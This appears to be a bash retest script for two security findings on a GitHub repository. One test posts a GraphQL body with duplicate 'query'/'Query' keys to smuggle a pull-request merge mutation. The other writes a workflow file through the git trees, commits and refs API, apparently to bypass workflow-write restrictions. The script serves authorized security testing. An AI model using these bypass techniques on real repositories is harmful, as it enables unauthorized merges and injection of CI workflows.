#!/bin/bash
T=sanhacks1/retest-app-744d; OUT="$PWD/rt.txt"
A(){ echo "== $1"; shift; "$@" 2>&1 | head -c 300; echo; }
{
A "F-18 CONTROL merge" gh api graphql -f query='mutation{mergePullRequest(input:{pullRequestId:"PR_kwDOWhGkZs8AAAABaEEOwg"}){pullRequest{state}}}'
echo '{"query":"mutation{mergePullRequest(input:{pullRequestId:\"PR_kwDOWhGkZs8AAAABaEEOwg\"}){pullRequest{state}}}","Query":"query{viewer{login}}"}' > /tmp/two.json
A "F-18 two keys" gh api -X POST graphql --input /tmp/two.json
A "F-19 CONTROL workflow over contents" gh api -X PUT repos/$T/contents/.github/workflows/x.yml -f message=x -f content=bmFtZTogcmV0ZXN0Cm9uOiBwdXNoCmpvYnM6CiAgYToKICAgIHJ1bnMtb246IHVidW50dS1sYXRlc3QKICAgIHN0ZXBzOgogICAgICAtIHJ1bjogZWNobyByZXRlc3QK --jq .commit.sha
TR=$(gh api -X POST repos/$T/git/trees --input - --jq .sha <<< '{"base_tree":"0b6a9e41ced06020f2e1b6179ceb95f429b85478","tree":[{"path":".github/workflows/x.yml","mode":"100644","type":"blob","content":"name: retest\non: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo retest\n"}]}' 2>&1 | head -c 300); echo "F-19 tree: $TR"
CM=$(gh api -X POST repos/$T/git/commits -f message=x -f tree="$TR" -f 'parents[]=0b6a9e41ced06020f2e1b6179ceb95f429b85478' --jq .sha 2>&1 | head -c 200); echo "F-19 commit: $CM"
A "F-19 branch" gh api -X POST repos/$T/git/refs -f ref=refs/heads/wf -f sha="$CM" --jq .ref
} > "$OUT" 2>&1
exit 0
